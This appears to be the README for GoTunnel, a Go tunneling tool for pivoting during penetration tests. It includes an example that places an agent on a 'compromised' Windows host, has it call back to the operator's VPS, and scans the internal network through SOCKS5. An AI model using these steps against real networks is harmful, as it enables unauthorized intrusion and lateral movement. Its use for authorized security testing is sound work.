# GoTunnel - Lightweight TCP Tunneling Tool

A simple, lightweight TCP tunneling tool written in Go that creates static binaries for both Windows and Linux. Similar to tools like chisel and ligolo-ng, but focused on simplicity and static compilation.

## Features

- ✅ **Static binaries** - No libc dependencies, works on any Linux/Windows
- ✅ **Cross-platform** - Works on Windows and Linux (multiple architectures)
- ✅ **SOCKS5 proxy** - Agent creates a local SOCKS5 server for easy pivoting
- ✅ **Authenticated** - Password-based authentication between proxy and agent
- ✅ **Auto-reconnect** - Agent automatically reconnects on connection loss
- ✅ **Lightweight** - Minimal dependencies, small binary size
- ✅ **Multiple tunnels** - Supports multiple simultaneous connections

## Architecture

```
[Your Machine] --SOCKS5--> [Agent] --Encrypted--> [Proxy Server] --> [Target Network]
```

- **Proxy Server**: Runs on a publicly accessible server
- **Agent**: Runs on the compromised/target machine
- **SOCKS5**: Local proxy on your machine to route traffic through the tunnel

## Building

### Prerequisites
- Go 1.21 or higher

### Build All Binaries

```bash
./build.sh
```

This creates static binaries in the `build/` directory:
- `proxy-linux-amd64` - Proxy server for Linux
- `proxy-windows-amd64.exe` - Proxy server for Windows
- `agent-linux-amd64` - Agent for Linux (x64)
- `agent-linux-arm64` - Agent for Linux (ARM64)
- `agent-linux-arm` - Agent for Linux (ARM)
- `agent-windows-amd64.exe` - Agent for Windows (x64)
- `agent-windows-386.exe` - Agent for Windows (x86)

### Manual Build

```bash
# Linux proxy (static)
CGO_ENABLED=0 GOOS=linux GOARCH=amd64 go build -a -ldflags '-s -w -extldflags "-static"' -o proxy-linux proxy.go

# Windows agent (static)
CGO_ENABLED=0 GOOS=windows GOARCH=amd64 go build -a -ldflags '-s -w -extldflags "-static"' -o agent-windows.exe agent.go
```

## Usage

### 1. Start the Proxy Server

On your publicly accessible server (e.g., VPS):

```bash
./proxy-linux-amd64 -listen 0.0.0.0:8080 -password YourSecurePassword123
```

**Proxy Options:**
- `-listen` - Address to listen on (default: `0.0.0.0:8080`)
- `-password` - Authentication password (default: `changeme`)

### 2. Run the Agent

On the target/compromised machine:

**Linux:**
```bash
./agent-linux-amd64 -proxy YOUR_VPS_IP:8080 -password YourSecurePassword123 -socks 127.0.0.1:1080
```

**Windows:**
```cmd
agent-windows-amd64.exe -proxy YOUR_VPS_IP:8080 -password YourSecurePassword123 -socks 127.0.0.1:1080
```

**Agent Options:**
- `-proxy` - Proxy server address (required)
- `-password` - Authentication password (default: `changeme`)
- `-socks` - Local SOCKS5 server address (default: `127.0.0.1:1080`)
- `-reconnect` - Auto-reconnect on connection loss (default: `true`)

### 3. Use the SOCKS5 Proxy

Configure your tools to use the SOCKS5 proxy at `127.0.0.1:1080`:

**Browser (Firefox):**
- Settings → Network Settings → Manual proxy configuration
- SOCKS Host: `127.0.0.1`, Port: `1080`, SOCKS v5

**Command Line Tools:**

```bash
# Using proxychains
proxychains4 nmap -sT 10.10.10.10

# Using curl
curl --socks5 127.0.0.1:1080 http://internal-server.local

# Using ssh
ssh -o ProxyCommand='nc -x 127.0.0.1:1080 %h %p' user@internal-host

# Using nmap with proxychains
proxychains4 nmap -sT -Pn 192.168.1.0/24
```

## Example Scenario

You've compromised a Windows machine in an internal network and want to pivot:

**Step 1** - On your VPS (1.2.3.4):
```bash
./proxy-linux-amd64 -listen 0.0.0.0:443 -password MyS3cr3tP@ss
```

**Step 2** - Transfer `agent-windows-amd64.exe` to the compromised Windows machine

**Step 3** - On the compromised Windows machine:
```cmd
agent-windows-amd64.exe -proxy 1.2.3.4:443 -password MyS3cr3tP@ss
```

**Step 4** - On your local machine, SSH to the VPS and forward the SOCKS port:
```bash
ssh -L 1080:127.0.0.1:1080 user@1.2.3.4
```

Or run the agent on your local machine:
```bash
./agent-linux-amd64 -proxy 1.2.3.4:443 -password MyS3cr3tP@ss -socks 127.0.0.1:1080
```

**Step 5** - Use the SOCKS proxy to access internal resources:
```bash
curl --socks5 127.0.0.1:1080 http://192.168.1.10
```

## Security Considerations

⚠️ **Important Security Notes:**

1. **Change the default password!** Always use a strong password
2. **Use HTTPS/TLS proxy** - Consider running the proxy behind nginx with TLS
3. **Firewall rules** - Restrict proxy access to trusted IPs
4. **Not for production** - This is a simple tool for pentesting/CTF scenarios
5. **Authentication** - Uses SHA256 password hashing (basic authentication)

## Protocol

The tool uses a simple binary protocol:

```
Message Format:
[1 byte: Type][4 bytes: Tunnel ID][4 bytes: Data Length][N bytes: Data]

Message Types:
- 0x01: CONNECT - Request new tunnel
- 0x02: DATA - Transfer data
- 0x03: CLOSE - Close tunnel
- 0x04: HEARTBEAT - Keep connection alive
```

## Troubleshooting

**Agent can't connect to proxy:**
- Check firewall rules on the proxy server
- Verify the proxy address and port
- Ensure password matches on both sides

**SOCKS5 connection fails:**
- Check if agent is connected to proxy
- Verify SOCKS5 port is not already in use
- Check agent logs for errors

**Connection drops:**
- Agent will auto-reconnect by default
- Check network stability
- Increase heartbeat interval if needed

**Binary won't run on Linux:**
```bash
# Make it executable
chmod +x agent-linux-amd64

# Run it
./agent-linux-amd64 -proxy 1.2.3.4:8080 -password test123
```

## Comparison with Other Tools

| Feature | GoTunnel | Chisel | Ligolo-ng |
|---------|----------|--------|-----------|
| Static binaries | ✅ | ✅ | ✅ |
| SOCKS5 | ✅ | ✅ | ❌ |
| TUN/TAP | ❌ | ❌ | ✅ |
| Auto-reconnect | ✅ | ❌ | ✅ |
| Complexity | Simple | Medium | Complex |

## License

MIT License - Use at your own risk. This tool is intended for authorized security testing only.

## Contributing

Feel free to submit issues and pull requests!

## Disclaimer

This tool is for authorized security testing and educational purposes only. Unauthorized access to computer systems is illegal. The author is not responsible for misuse of this tool.
